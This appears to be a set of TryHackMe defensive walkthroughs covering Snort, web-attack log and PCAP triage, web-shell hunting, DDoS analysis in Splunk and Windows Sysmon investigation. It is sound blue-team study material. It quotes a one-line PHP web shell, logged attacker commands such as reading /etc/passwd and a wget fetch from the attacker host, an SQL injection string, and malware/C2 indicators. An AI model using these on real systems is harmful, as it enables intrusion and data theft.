![Snort Summary 16896]
<img width="998" height="612" alt="3 5" src="https://github.com/user-attachments/assets/bd72f689-5974-47a3-9499-16adcdede0c4" />

![Snort Full Dump -X]
<img width="996" height="609" alt="3 14" src="https://github.com/user-attachments/assets/d56335dc-d1a1-4a8a-97a7-055ace25c86c" />

---

## Task 6: Operation Mode 2 — Packet Logger Mode
Logged captured network traffic to disk in human-readable **ASCII** format inside the current directory:

```bash
sudo snort -dev -K ASCII -l .
```

| Flag | Purpose |
| :--- | :--- |
| `-dev` | Combines `-d` (payload), `-e` (link-layer header), and `-v` (verbose) |
| `-K ASCII` | Saves captured packets as readable ASCII text files instead of binary pcap |
| `-l .` | Sets the log output directory to the current folder |

### Findings from Logged Directories & `snort.log.1640048004`
1. **Log File Ownership:** Because Snort ran with `sudo`, generated IP directories (e.g., `145.254.160.237`) were owned by `root`. Reassigned ownership to access them:
   ```bash
   sudo chown ubuntu -R 145.254.160.237
   cd 145.254.160.237 && ls
   ```
   * **Sessions Found:** `TCP:3371-80`, `TCP:3372-80`, and **`UDP:3009-53`** (source port connecting to DNS port 53 is **`3009`**).
2. **Reading First 10 Packets:**
   ```bash
   snort -r snort.log.1640048004 -n 10
   ```
   * **4th Packet IP ID / Traffic:** `145.254.160.237:3372` ↔ `65.208.228.223:80` (TCP).
3. **Inspecting Payloads with `-X`:**
   ```bash
   snort -r snort.log.1640048004 -n 4 -X
   snort -r snort.log.1640048004 -n 8 -X
   ```
   * Packet 4 revealed an HTTP request with `Referer: http://www.ethereal.com/development.html`.
   * Packet 8 revealed `Ack: 0x38AFFFF3` and HTML body content (`search.html`, `topformtext`).
4. **Filtering with BPF (Berkeley Packet Filter):**
   ```bash
   snort -r snort.log.1640048004 "tcp and port 80"
   ```
   * **Total Matching Packets:** **`41`**

![Snort ASCII Logging]
<img width="995" height="616" alt="4 2" src="https://github.com/user-attachments/assets/33d738c0-9486-4161-bb7e-255809189b5d" />

![Log Directories]
<img width="995" height="608" alt="4 3" src="https://github.com/user-attachments/assets/4972fba9-9b1c-4567-9252-2aec2d72d706" />

![Chown and Session Files]
<img width="993" height="615" alt="4 4" src="https://github.com/user-attachments/assets/ad39d0e5-13b3-41b5-80b0-9fad5ab2c852" />

![Read Log -n 10]
<img width="994" height="608" alt="4 6" src="https://github.com/user-attachments/assets/0ed93c60-02b4-489d-9f31-ec8b2f07e083" />

![Read Log -n 4 -X]
<img width="994" height="613" alt="4 8" src="https://github.com/user-attachments/assets/e276d850-078a-4029-b2fd-eca7ae7c6f9c" />

![Read Log -n 8 -X]
<img width="995" height="615" alt="4 11" src="https://github.com/user-attachments/assets/820ad4ff-50d5-45be-995d-7362c88409dd" />

![BPF Filter TCP Port 80]
<img width="996" height="614" alt="4 12" src="https://github.com/user-attachments/assets/0c77b9f3-eba0-4783-b5ac-b6f1b97699d0" />

![BPF Filter Total 41]
<img width="995" height="611" alt="4 13" src="https://github.com/user-attachments/assets/4ee4282a-4981-4035-8c25-a81c45b81ea1" />

---

## Task 7: Operation Mode 3 — IDS/IPS Mode
Configured a basic detection rule in `/etc/snort/rules/local.rules` to trigger on any ICMP packet:

```text
alert icmp any any -> any any (msg: "ICMP Packet Found"; sid:1000001; rev:1;)
```

### Modes Tested
* **Disable Logging (`-N`):**
  ```bash
  sudo snort -c /etc/snort/snort.conf -N
  ```
* **Daemon / Background Mode (`-D`):**
  ```bash
  sudo snort -c /etc/snort/snort.conf -D
  ps -ef | grep snort
  ```
  * Verified Snort running as a background daemon (`PID 1723`).
* **Alert Modes (`-A`):**
  * `-A console` — Prints fast-style alerts directly to the terminal in real time.
  * `-A cmg` — Prints alert headers plus payload in hex/ASCII format.
  * `-A fast` — Logs timestamp, alert message, IPs, and ports to the `alert` file.
  * `-A full` — Logs full alert details including packet headers to the `alert` file.
  * `-A none` — Suppresses alert output.

### TASK-7 Exercise (HTTP Inspect Preprocessor)
```bash
sudo snort -c /etc/snort/snort.conf -A full -l .
```
* **Total Packets Processed:** `834`
* **Detected HTTP `GET` Methods:** **`2`**
* **HTTP Response Gzip Packets Extracted:** `1` (`1272.00` compressed → `3608.00` decompressed bytes)

![Local Rule ICMP]
<img width="994" height="611" alt="5 2" src="https://github.com/user-attachments/assets/887064c3-a435-4c68-bcf2-1e6ca31c4b6f" />

![Daemon Mode]
<img width="996" height="612" alt="5 5" src="https://github.com/user-attachments/assets/aea6376f-2627-4ead-a9db-1e9042e8f219" />

![PS Grep Snort]
<img width="993" height="610" alt="5 6" src="https://github.com/user-attachments/assets/88ead45a-4b9b-4b15-83ac-c607b74538e7" />

![Alert Mode Console]
<img width="993" height="613" alt="5 7" src="https://github.com/user-attachments/assets/08540582-d836-4c19-ab58-19c26c3c9400" />

![Alert Mode CMG]
<img width="989" height="609" alt="5 11" src="https://github.com/user-attachments/assets/23fb462d-c74e-4a88-9036-fd11b9a66d93" />

![Alert Mode Fast]
<img width="994" height="612" alt="5 13" src="https://github.com/user-attachments/assets/508e153a-9b86-4449-b2dc-e3d6f4ea2f3e" />

![Alert Mode Full]
<img width="994" height="611" alt="5 15" src="https://github.com/user-attachments/assets/8f707366-1720-4d72-a7e4-10a27f5c192e" />

![Alert Mode None]
<img width="992" height="612" alt="5 17" src="https://github.com/user-attachments/assets/276edfe0-4205-44ba-b778-a0719dbefe83" />

![TASK-7 HTTP Inspect Stats]
<img width="998" height="647" alt="5 22" src="https://github.com/user-attachments/assets/46570fe8-ec3e-42b2-bcf3-5996f7b69978" />

---

## Task 8: Operation Mode 4 — PCAP Investigation
Used Snort's `-r` (single PCAP) and `--pcap-list` (multiple PCAPs) options to investigate recorded captures inside `~/Desktop/Task-Exercises/Exercise-Files/TASK-8`.

| Command | PCAP(s) | Total Packets | Alerts Generated |
| :--- | :--- | :---: | :---: |
| `sudo snort -c /etc/snort/snort.conf -A full -l . -r mx-1.pcap` | `mx-1.pcap` | `115` | `68` (with `snortv2.conf`) |
| `sudo snort -c /etc/snort/snort.conf -A full -l . -r mx-2.pcap` | `mx-2.pcap` | `230` | `340` |
| `sudo snort -c /etc/snort/snort.conf -A full -l . --pcap-list="mx-2.pcap mx-3.pcap"` | `mx-2.pcap`, `mx-3.pcap` | `690` | `1020` |

![MX-1 Snort Command]
<img width="994" height="607" alt="6 1" src="https://github.com/user-attachments/assets/36077ee2-da86-428b-9c8b-f50f9c8e157a" />

![MX-1 HTTP Inspect]
<img width="991" height="609" alt="6 3" src="https://github.com/user-attachments/assets/0e067f7a-6288-4e8c-bcf0-388a1ffaa117" />

![MX-1 Snortv2 Alerts]
<img width="996" height="610" alt="6 5" src="https://github.com/user-attachments/assets/b3aecf87-563d-4ef8-a8db-487b6772fea0" />

![MX-2 Alerts]
<img width="995" height="612" alt="6 7" src="https://github.com/user-attachments/assets/2f0a037c-0b79-416b-b7fc-e284f4cfbcaf" />

![Multi-PCAP List]
<img width="994" height="609" alt="6 9" src="https://github.com/user-attachments/assets/7741b238-2425-4372-9a3a-76ee73b5bddf" />

![Multi-PCAP Alerts]
<img width="993" height="611" alt="6 10" src="https://github.com/user-attachments/assets/60552c70-cba8-4a6a-a227-dec9e620904b" />

---

## Task 9: Snort Rule Structure & Custom Detection
Wrote and tested custom rules in `~/Desktop/Task-Exercises/Exercise-Files/TASK-9/local.rules` against `task9.pcap` (`3900` total packets).

### Rule Anatomy
```text
<action> <protocol> <src_ip> <src_port> <direction> <dst_ip> <dst_port> (<options>)
```
* **Action:** `alert`
* **Direction:** `<>` (bidirectional)
* **SID Ranges:** `1–99` (internal), `100–999,999` (official packages), `1,000,000+` (custom user rules)
* **Revision (`rev`):** Must be incremented whenever an existing rule is modified.

### Custom Rules & Results

| # | Goal | Rule Written | Packets / Alerts | Finding |
| :--- | :--- | :--- | :---: | :--- |
| 1 | Filter IP ID `35369` | `alert icmp any any <> any any (msg:"ICMP ID TEST";id:35369;sid:1000003;rev:1;)` | `1` | `192.168.121.2 -> 192.168.120.1` — **`TIMESTAMP REQUEST`** (ICMP Type 13) |
| 2 | Filter TCP `SYN` flag | `alert tcp any any <> any any (msg: "SYN FLAG TEST"; flags:S; sid: 100001; rev:1;)` | `1` | 1 packet matched (`0.026%`) |
| 3 | Filter TCP `PSH+ACK` flags | `alert tcp any any <> any any (msg: "PUSH_ACK FLAG TEST"; flags:P,A; sid: 100004; rev:1;)` | `216` | 216 packets matched (`5.538%`) |
| 4 | Filter same src & dst IP (UDP) | `alert udp any any <> any any (msg: "SAME-IP TEST"; sameip; sid: 100001; rev:1;)` | `7` | 7 UDP packets matched (`0.179%`) |

![IP ID Rules]
<img width="997" height="609" alt="7 5" src="https://github.com/user-attachments/assets/355fb0bc-b163-4f77-acca-20a2e7dfaf50" />

![ICMP Alert Output]
<img width="994" height="609" alt="7 6" src="https://github.com/user-attachments/assets/3ce9a1c3-7829-4aea-a2b8-124e9326d4de" />

![SYN Flag Rule]
<img width="995" height="614" alt="7 7" src="https://github.com/user-attachments/assets/17293946-1d3b-4455-a6f4-856893985a41" />

![SYN Flag Alerts]
<img width="991" height="614" alt="7 8" src="https://github.com/user-attachments/assets/96818f21-31c7-42a7-9e1d-a325dffd5172" />

![PSH+ACK Rule]
<img width="994" height="613" alt="7 9" src="https://github.com/user-attachments/assets/ebed435d-7bb6-4b13-8f4a-c919eb50d363" />

![PSH+ACK Alerts]
<img width="995" height="614" alt="7 10" src="https://github.com/user-attachments/assets/00304f43-7821-485a-979a-e10b780ec1db" />

![SAME-IP Rule]
<img width="993" height="612" alt="7 11" src="https://github.com/user-attachments/assets/654d2539-75e7-42e4-930b-ed39c785a181" />

![SAME-IP Alerts]
<img width="994" height="615" alt="7 12" src="https://github.com/user-attachments/assets/5e3de1f7-815f-465f-bb55-501ceded2ecb" />

---

## Key Takeaways
* Snort operates in three core modes: **Sniffer (`-v`, `-d`, `-e`, `-X`)**, **Packet Logger (`-l`, `-K ASCII`)**, and **IDS/IPS (`-c`, `-A`)**, plus offline **PCAP analysis (`-r`, `--pcap-list`)**.
* Always validate rule and configuration syntax with `-T` before deploying Snort.
* When modifying existing rules, increment `rev:` and keep `sid:` unique across active rules.



# TryHackMe — Detecting Web Attacks Walkthrough

## Overview
Hands-on investigation of web attack artifacts using **Apache access log analysis** and **Wireshark PCAP inspection** (`traffic.pcap`), covering directory enumeration, credential brute-forcing, HTTP redirects, and SQL injection database extraction.

* **Attacker IP:** `192.168.1.10`
* **Target / Server IP:** `192.168.1.9` (Apache/2.4.52 Ubuntu)
* **Capture / Log Timestamp Window:** `20/Aug/2025 07:37:38` – `07:38:20 UTC`
* **Tools Used:** Terminal (`cat`), Wireshark

---

## 1. Web Log Triage — Enumeration & Brute-Force (`access.log`)
Inspecting `access.log` on the Desktop immediately surfaces two automated attack patterns originating from `192.168.1.10`:

* **Directory / Endpoint Fuzzing:** Rapid `GET` requests to paths such as `/login.php`, `/social`, `/images`, `/manage`, `/corporate`, `/company`, `/files`, `/home`, `/catalog`, `/products`, `/features`, `/jobs`, and `/adminpanel` using the **`FFUF v2.1.0`** User-Agent (mix of `200` and `404` responses).
* **Credential Brute-Forcing:** High-volume `GET` / login attempts targeting `/login.php` with **`Mozilla/5.0 (Hydra)`** (`200` status, `403` bytes).

![Apache access.log showing FFUF and Hydra traffic](assets/1.1.jpg)

---

## 2. Packet Capture Triage — SYN Burst & Redirect Filtering (`traffic.pcap`)
Opening `traffic.pcap` in Wireshark correlates the log activity with network-level behavior:

* **TCP SYN Burst:** Frames `1–13` show rapid outbound `TCP [SYN]` packets from `192.168.1.10` (ephemeral ports `35174`, `35172`, `35190`, etc.) to `192.168.1.9:80`, followed by `[SYN, ACK]` and `[ACK]` handshakes.
* **Redirect Filtering:** Applying the display filter `http.response.code == 302` isolates **Frame 327** (`192.168.1.9` → `192.168.1.10`, `HTTP/1.1 302 Found`).

![Wireshark SYN burst in traffic.pcap]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/e75e4793-47c3-4fd3-8f92-3b70c8114455" />

![Wireshark filter for HTTP 302 responses]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/d24c9522-2698-4bff-b0b8-f6feb0bdeb6b" />

---

## 3. Brute-Force Credential & Session Analysis (Streams 32 / Frames 316 & 327)
Drilling into the login exchange confirms a successful authentication redirect:

* **Response (Frame 327):** Returns `HTTP/1.1 302 Found` with `Location: /account`, referencing **`Request in frame: 316`** (`http://192.168.1.9/login.php`).
* **Request (Frame 316):** `POST /login.php HTTP/1.0` (`application/x-www-form-urlencoded`) from `192.168.1.10:33994` using `Mozilla/5.0 (Hydra)` and `PHPSESSID=o137k6rt2ivjj8tddthlclfckc7`.
  * **Username:** `admin`
  * **Password:** `astrongpassword123`
* **HTTP Stream (`tcp.stream eq 32`):** Confirms the full cleartext `POST` body (`username=admin&password=astrongpassword123`) followed by the `302 Found` redirect to `/account`.

![Wireshark Frame 327 response details]
<img width="1366" height="647" alt="2 3" src="https://github.com/user-attachments/assets/310f2b06-d86e-41d7-ba7b-78945790c846" />

![Wireshark Frame 316 POST credentials]
<img width="1365" height="646" alt="2 4" src="https://github.com/user-attachments/assets/2c2aa72c-2ebb-492d-81b1-057760bd28f2" />

![Wireshark Follow HTTP Stream 32]
<img width="1366" height="647" alt="2 5" src="https://github.com/user-attachments/assets/65fe21b5-3e18-4d5e-9091-e4894db67884" />

---

## 4. SQL Injection & Database Exposure (Stream 44)
Following **`tcp.stream eq 44`** reveals a `200 OK` (`gzip`) response on the **Change Username / Search Users** page:

* **Vulnerable Query Reflected in Debug Output:**
  ```sql
  SELECT id, username, email FROM users WHERE username LIKE '%%' OR '1'='1%'
  ```
* **Exposed Records:** Dumps rows for `alice`, `bob`, `admin`, and `flag` (note: redact or handle lab flags according to your repo/writeup rules before publishing publicly).

![Wireshark Follow HTTP Stream 44 SQLi debug output]
<img width="1366" height="647" alt="2 6" src="https://github.com/user-attachments/assets/f32f5776-a08b-4516-a67d-2ed23a523408" />

---

## Key Takeaways & Defensive Recommendations
* **Disable Verbose SQL / Debug Output:** Never echo raw SQL queries or database rows in production HTTP responses.
* **Use Parameterized Queries:** Replace string-concatenated `LIKE` clauses with prepared statements and strict input validation.
* **Enforce HTTPS & Strong Auth Controls:** Cleartext `HTTP/1.0` `POST` traffic exposes credentials and session cookies; pair TLS with rate limiting, MFA, and account lockouts against Hydra/FFUF bursts.
* **Alerting & Log Monitoring:** Baseline `404` spikes per source IP and anomalous User-Agents (`FFUF`, `Hydra`) in SIEM/IDS rules.



# TryHackMe — Detecting Web Shells Walkthrough

## Overview
Hands-on investigation of web shell deployment, usage, and detection on a compromised Linux/WordPress server. This walkthrough covers interacting with a live PHP web shell, hunting for recently created PHP files using `find`, triaging Apache access logs for reconnaissance and upload activity, and inspecting attacker artifacts in `/var/www/html/wordpress/wp-content/uploads`.

* **Attacker IP:** `203.0.113.66` (with internal/secondary test requests from `192.168.1.10` and `192.168.1.2`)
* **Web Shell Files:** `awebshell.php` (live demo), `shadyshell.php` (WordPress compromise)
* **Room Completed:** 7 Tasks | 112 Points | 146-Day Streak
* **Tools Used:** Firefox, `find`, `cat`, `grep`, `ls`

---

## 1. Interacting with a Live Web Shell (`awebshell.php`)
Accessed the **Simple Web Shell** hosted at `http://10.48.169.172:8080/files/awebshell.php` to observe how attackers execute OS commands via URL query parameters (`?cmd=`):

* **User Context:** `?cmd=whoami` → returned `www-data`
* **Directory Listing:** `?cmd=ls` → revealed `awebshell.php` and `flag.txt`
* **File Read:** `?cmd=cat+flag.txt` → retrieved `THM{W3b_Sh3ll_Usag3}`

![Web shell whoami]
<img width="1366" height="647" alt="1 1" src="https://github.com/user-attachments/assets/2428d718-b5ef-4b82-91f7-ebabc34870e5" />

![Web shell ls]
<img width="1366" height="647" alt="1 2" src="https://github.com/user-attachments/assets/60691cb9-91a4-4ba8-b222-dc5adc3e4e57" />

![Web shell flag]
<img width="1366" height="647" alt="1 3" src="https://github.com/user-attachments/assets/7ebffad3-5dfa-4993-9696-3369046c64bc" />

---

## 2. File System Hunting with `find`
Searched `/var/www` for PHP files created within a specific timeframe (`2025-07-01` to `2025-08-01`) to narrow down suspicious scripts:

```bash
find /var/www -type f -name "*.php" -newerct "2025-07-01" ! -newerct "2025-08-01"
```

* Returned WordPress theme and core PHP files under `/var/www/html/wordpress/wp-content/themes/twentytwentyone/` along with `wp-comments-post.php`, `xmlrpc.php`, and `wp-signup.php`.

![Find PHP files command]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/52303669-f5c1-490e-904c-732c40a5ffbf" />

![Find PHP files output]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/7fe26773-2e57-4f19-973d-a8a8048fa55e" />

---

## 3. Apache Access Log Triage (`/var/log/apache2/access.log`)
Investigated `/var/log/apache2/access.log` to trace reconnaissance, file upload, and post-exploitation command execution:

* **Baseline Traffic:** Legitimate WordPress browsing (`200` and `301` responses) from `192.168.1.10` (Firefox/128.0) and `192.168.1.2` (Chrome/137.0.0.0).
* **Directory Enumeration (`404` Spikes):**
  ```bash
  cat /var/log/apache2/access.log | grep "404"
  ```
  * Revealed automated scanning from `203.0.113.66` using the **`ashadyagent/1.1`** User-Agent against paths like `/dev`, `/wp-admin`, `/themes`, `/config`, `/db_backup`, `/adminer`, `/hidden`, `/secret`, `/shell`, and `/admin-panel`.
* **Successful `200` Requests & Upload Form Discovery:**
  ```bash
  cat /var/log/apache2/access.log | grep "200"
  ```
  * Showed `203.0.113.66` (`ashadyagent/1.1`) reaching `/wordpress/wp-content/uploads/` and `/wordpress/wp-content/uploads/upload_form.php`.
* **Web Shell Upload (`POST`):**
  ```bash
  cat /var/log/apache2/access.log | grep "POST"
  ```
  * Isolated the upload event from `203.0.113.66` (`curl/8.14.1`):
    ```text
    POST /wordpress/wp-content/uploads/upload_form.php?file=shadyshell.php HTTP/1.1 200
    ```
* **Command Execution Trace (`shadyshell.php` & `cmd=`):**
  ```bash
  cat /var/log/apache2/access.log | grep "shadyshell.php"
  cat /var/log/apache2/access.log | grep "cmd="
  ```
  * Logged attacker commands executed via `?cmd=`:
    * `whoami`
    * `id`
    * `uname -a`
    * `ls -la /home`
    * `cat /etc/passwd` (also observed from `192.168.1.10`)
    * `wget http://203.0.113.66:8000/linpeas.sh`

![Apache access.log baseline]
<img width="1366" height="647" alt="3 1" src="https://github.com/user-attachments/assets/8cf8454d-362d-4085-9dfa-65cd7e9593e3" />

![Apache access.log 404 grep]
<img width="1366" height="647" alt="3 2" src="https://github.com/user-attachments/assets/d5445193-dfa1-4e1a-9834-3106895ed7d7" />

![Apache access.log 200 grep]
<img width="1366" height="647" alt="3 3" src="https://github.com/user-attachments/assets/ea20064a-15f7-4ebc-8cf8-02dc622f89da" />

![Apache access.log upload_form]
<img width="1366" height="647" alt="3 4" src="https://github.com/user-attachments/assets/dde52b49-43ca-4428-8c1b-6fdec42772ac" />

![Apache access.log POST grep]
<img width="1366" height="647" alt="3 5" src="https://github.com/user-attachments/assets/11a6e006-faea-4a35-8ee9-0fc8e2c2086c" />

![Apache access.log shadyshell.php grep]
<img width="1366" height="647" alt="3 6" src="https://github.com/user-attachments/assets/e5010faa-5e99-4954-9446-55479634adeb" />

![Apache access.log cmd= grep]
<img width="1366" height="647" alt="3 7" src="https://github.com/user-attachments/assets/7cfd3477-abe2-42ce-9ce3-7c98083771dc" />

---

## 4. Artifact Inspection & Room Completion
Navigated to `/var/www/html/wordpress/wp-content/uploads` to inspect the dropped files:

```bash
cd /var/www/html/wordpress/wp-content/uploads
ls
cat linpeas.sh
cat shadyshell.php
```

* **Files Found:** `2025/`, `customerinfo.pdf`, `linpeas.sh`, `pic1.png`, `pic2.png`, `shadyshell.php`.
* **`linpeas.sh`:** Contains placeholder text (`this is not a real linpeas privesc script`).
* **`shadyshell.php`:** Simple command-execution shell:
  ```php
  <?php system($_GET['cmd']); ?>
  ```
  Includes the comment flag: `THM{W3b_Sh3ll_Int3rnals}`.

![Uploads folder artifact inspection]
<img width="1366" height="647" alt="3 8" src="https://github.com/user-attachments/assets/7981b9ba-dc88-41b1-8fc6-1951fab94b16" />

![TryHackMe Detecting Web Shells completed]
<img width="1366" height="647" alt="4" src="https://github.com/user-attachments/assets/87c3ff13-2eb2-46d7-83be-0139ea255179" />


---

## Key Takeaways & Defensive Recommendations
* **Restrict Upload Directories:** Disable PHP execution inside writable upload paths (e.g., `/wp-content/uploads/`) via Apache/Nginx configuration.
* **Monitor Web Logs for Anomalies:** Alert on suspicious User-Agents (`ashadyagent`, `curl`), bursts of `404` responses, `POST` requests to upload scripts, and query strings containing `cmd=`, `whoami`, `cat /etc/passwd`, or `wget`.
* **Audit File Integrity:** Regularly check web roots for newly created or modified `.php` files using `find` or File Integrity Monitoring (FIM).



# TryHackMe — Detecting Web DDoS Walkthrough

## Overview
Hands-on investigation of volumetric/application-layer HTTP flood activity using **Apache access log triage** and **Splunk Enterprise SPL queries**. The walkthrough covers identifying automated `curl` traffic hitting `/login`, measuring endpoint concentration and unique source IPs, spotting non-browser User-Agents, correlating `503 Service Unavailable` spikes, and verifying room completion.

* **SIEM / Tooling:** Splunk Enterprise (`localhost:8000`, `index="main"`), Terminal (`cat`)
* **Observed Log Sources:** Desktop `access.log` and `access_ddos.log` (`sourcetype=access_combined`)
* **Room Completion:** 7 Tasks | 120 Points | 146-Day Streak

---

## 1. Access Log Triage — Detecting Automated Login Flooding (`access.log`)
Inspecting `~/Desktop/access.log` distinguishes normal user browsing from scripted flooding:

* **Baseline Traffic:** Legitimate `GET` requests from `192.168.1.5` (Windows Chrome/Edge) and `192.168.1.10` (Linux Firefox/128.0) across `/`, `/products/`, `/blog/`, and `/support/` with `200`, `304`, and occasional `404` responses.
* **Anomalous Flood:** Repeated `GET /login HTTP/1.1` requests from **`203.12.23.195`** using **`curl/7.88.1`**, initially returning `200 519` before degrading into **`503 267`** responses as server capacity is exhausted.

![Access log baseline and curl flood]
<img width="1366" height="647" alt="1 1" src="https://github.com/user-attachments/assets/7af9cb4e-ad1c-49aa-8244-187936212a7a" />

![Access log /login requests]
<img width="1366" height="647" alt="1 2" src="https://github.com/user-attachments/assets/33266036-2fc6-4fcd-8a98-4226a2866de7" />

![Access log transitioning to 503 responses]
<img width="1366" height="647" alt="1 3" src="https://github.com/user-attachments/assets/6ce1bbe0-fdab-4b86-bb01-46224472d869" />

---

## 2. Splunk Enterprise Investigation (`index="main"`)
Queried `2,528` indexed web events in Splunk to profile the attack surface, distributed sources, and server impact:

| SPL Query | Purpose | Key Finding |
| :--- | :--- | :--- |
| `index="main"` | Verify ingestion & sample events | `2,528` events (`access_combined`, including `503` on `/faq`) |
| `index="main" \| top uri` | Rank targeted endpoints | **`/search`** dominates with **`2,068` hits (`81.80%`)** |
| `index="main" uri="/search" \| top clientip` | Identify top flood sources | `203.0.113.7` leads (`50`), followed by `.37` (`48`), `.43` (`45`), `.41` (`45`), `.40` (`44`) |
| `index="main" \| stats dc(clientip) as unique_ips` | Measure source distribution | **`100`** unique client IPs across the index |
| `index="main" uri="/search" \| stats dc(clientip) as unique_ips` | Measure distributed `/search` senders | **`60`** unique client IPs targeting `/search` |
| `index="main" \| top useragent` | Spot scripted/bot clients | `Java/1.8.0_181` (`135`), `python-requests/2.25.1` (`130`), `curl` (`129`), `CustomAgent/1.0` (`129`) |
| `index="main" \| timechart span=1s count by request` | Inspect per-second request rate | High-volume burst around `2025-09-03 13:12:22`–`13:12:29` (`span=1s` exceeded 50k row limit) |
| `index="main" status=503 \| table _time clientip uri` | Correlate `503` outages with IPs | Burst of `503`s on `/search` from `203.0.113.x` at `13:12:31`, plus `10.10.0.x` clients on `/contact`, `/blog`, `/support` |

![Splunk main index search]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/d935b715-dd93-43ad-bffb-f75eecba4a20" />

![Splunk top uri statistics]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/94513e71-9fdf-42bd-850d-eb3336f6b3f5" />

![Splunk top clientip on /search]
<img width="1366" height="647" alt="2 3" src="https://github.com/user-attachments/assets/b0c3f28e-ed8f-4f9f-9b09-bc5906a2cbd6" />

![Splunk distinct client IPs]
<img width="1366" height="647" alt="2 4" src="https://github.com/user-attachments/assets/bbf8c970-43a8-496b-94b0-068734cab705" />

![Splunk distinct IPs on /search]
<img width="1366" height="647" alt="2 5" src="https://github.com/user-attachments/assets/9bd492e9-cbb0-4760-92d2-4cd27f7a8249" />

![Splunk top useragent statistics]
<img width="1366" height="647" alt="2 6" src="https://github.com/user-attachments/assets/e1aa7028-da8c-41e8-80b9-8de9df336181" />

![Splunk timechart per second]
<img width="1366" height="647" alt="2 7" src="https://github.com/user-attachments/assets/32f8eee7-758b-493a-9a1b-5595aba4c0c7" />

![Splunk 503 status table]
<img width="1366" height="647" alt="2 8" src="https://github.com/user-attachments/assets/3e7e0b1a-504f-4372-8269-f17894adf92d" />

---

## 3. Room Completion
Completed all 7 tasks in **Detecting Web DDoS**, earning **120 points** and maintaining a **146-day streak**.

![TryHackMe Detecting Web DDoS completed]
<img width="1366" height="647" alt="3" src="https://github.com/user-attachments/assets/d019ff2a-8a52-433a-a4ad-0672c1f4a1ec" />

---

## Key Takeaways & Defensive Recommendations
* **Rate Limiting & Connection Throttling:** Apply per-IP and per-URI rate limits (especially on high-cost endpoints like `/search` and `/login`) to prevent `503` exhaustion.
* **Bot & User-Agent Controls:** Challenge or block non-browser/scripted clients (`curl`, `python-requests`, `Java`, `CustomAgent`) when they exhibit high-frequency bursts.
* **Distributed Mitigation:** Single-IP blocks fail against multi-IP waves (`60+` IPs on `/search`); pair WAF/CDN edge defenses with SIEM alerting on `503` spikes.



# TryHackMe — Windows Logging for SOC Walkthrough

## Overview
Hands-on SOC investigation of Windows event logs, Sysmon telemetry, local accounts, and PowerShell command history to reconstruct an intrusion on `THM-PC`. The walkthrough covers inspecting `.evtx` files in **Event Viewer**, querying XML/EventData fields via **PowerShell ISE (`Get-WinEvent`)**, correlating DNS/network/file-creation IOCs, and auditing `ConsoleHost_history.txt` for post-exploitation activity.

* **Host Investigated:** `THM-PC`
* **Compromised User:** `THM-PC\sarah.miller`
* **Malware / Payload:** `ckjg.exe` (downloaded from `http://gettsveriff.com/bgj3/ckjg.exe`)
* **C2 / Infrastructure:** `193.46.217.4:7777`, `hkfasfsafg.click` (NXDOMAIN/failed `fshjaifhajfa.click`)
* **Room Completion:** 8 Tasks | 128 Points | 147-Day Streak
* **Tools Used:** Windows File Explorer, Event Viewer, PowerShell ISE (`Get-WinEvent`), Notepad

---

## 1. Windows Event Log Locations & Security Triage (`Practice-Security.evtx`)
Located native Windows event logs under `C:\Windows\System32\winevt\Logs` and opened the saved lab captures in **Event Viewer** (`Practice-Security.evtx` — 84 total events):

* **Failed Logon (Event ID `4625`):** Audit Failure from source address **`10.10.53.248`** (port `0`) on `5/17/2025 10:53:30 PM`.
* **Successful Logon (Event ID `4624`):** Audit Success for `THM-PC\Administrator` with Logon ID **`0x183C36D`**.
* **Account Creation (Event ID `4720`):** `Administrator` created target account **`svc_sysrestore`** (`S-1-5-21-1966530601-3185510712-10604624-1013`).
* **Group Changes (Event ID `4732`):** Three group-management events targeting **`Remote Desktop Users`** and **`Backup Operators`** (privilege/access staging).

![Windows winevt Logs folder]
<img width="1366" height="647" alt="1 1" src="https://github.com/user-attachments/assets/b146d3a0-7aed-48b5-801c-012f8d8032eb" />

![Event Viewer 4625 failed logon]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/56156996-a575-42cd-8cd7-28e01850333d" />

![Event Viewer 4624 Administrator logon]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/d22bc746-cd64-4e6a-8f3f-f302cf346d5a" />

![Event Viewer 4720 svc_sysrestore account]
<img width="1366" height="647" alt="3 1" src="https://github.com/user-attachments/assets/d546f502-f009-40d8-90d7-415e43bcc185" />

![Event Viewer 4732 Remote Desktop Users]
<img width="1366" height="647" alt="3 2" src="https://github.com/user-attachments/assets/b8b5fe01-798a-46ab-ba44-5480c1355e4c" />

![Event Viewer 4732 Backup Operators]
<img width="1366" height="647" alt="3 3" src="https://github.com/user-attachments/assets/43f64f50-5ce3-490f-a85a-344288194b64" />

---

## 2. Sysmon Telemetry Analysis with PowerShell (`Practice-Sysmon.evtx`)
Used PowerShell ISE and `Get-WinEvent` with XPath filters and XML `EventData` parsing to reconstruct `sarah.miller`'s compromise on `5/18/2025`:

| Sysmon Event ID | Activity | Key Indicators |
| :---: | :--- | :--- |
| **1** (Process Create) | Browser & recon execution | `chrome.exe`, `elevation_service.exe`, `notepad.exe`, `WMIC.exe` (`computersystem get domain`), and `C:\Users\sarah.miller\Downloads\ckjg.exe` |
| **15** (FileCreateStreamHash) | Download & persistence | `Zone.Identifier` showing `HostUrl=http://gettsveriff.com/bgj3/ckjg.exe`; dropped `Startup\DeleteApp.url` and temp file `cf32ce4b-cbe2-4ea3-81eb-05b892df0405.tmp` |
| **3** (NetworkConnect) | Outbound C2 socket | `ckjg.exe` (PID `1460`) connected from `10.10.57.125:50558` to **`193.46.217.4:7777`** |
| **22** (DnsQuery) | C2 domain resolution | Queried **`hkfasfsafg.click`** (`QueryStatus: 0` → `::ffff:193.46.217.4`) and `fshjaifhajfa.click` (`QueryStatus: 9003`) |

![Sysmon Event ID 1 process table]
<img width="1366" height="647" alt="4 1" src="https://github.com/user-attachments/assets/ce024984-3cfa-4c88-820a-cb713506e099" />

![Sysmon Event ID 15 Zone.Identifier]
<img width="1366" height="647" alt="4 2" src="https://github.com/user-attachments/assets/1f8dd5a9-97ae-4582-ac5c-8cde6df7c032" />

![Sysmon Event ID 15 Startup persistence]
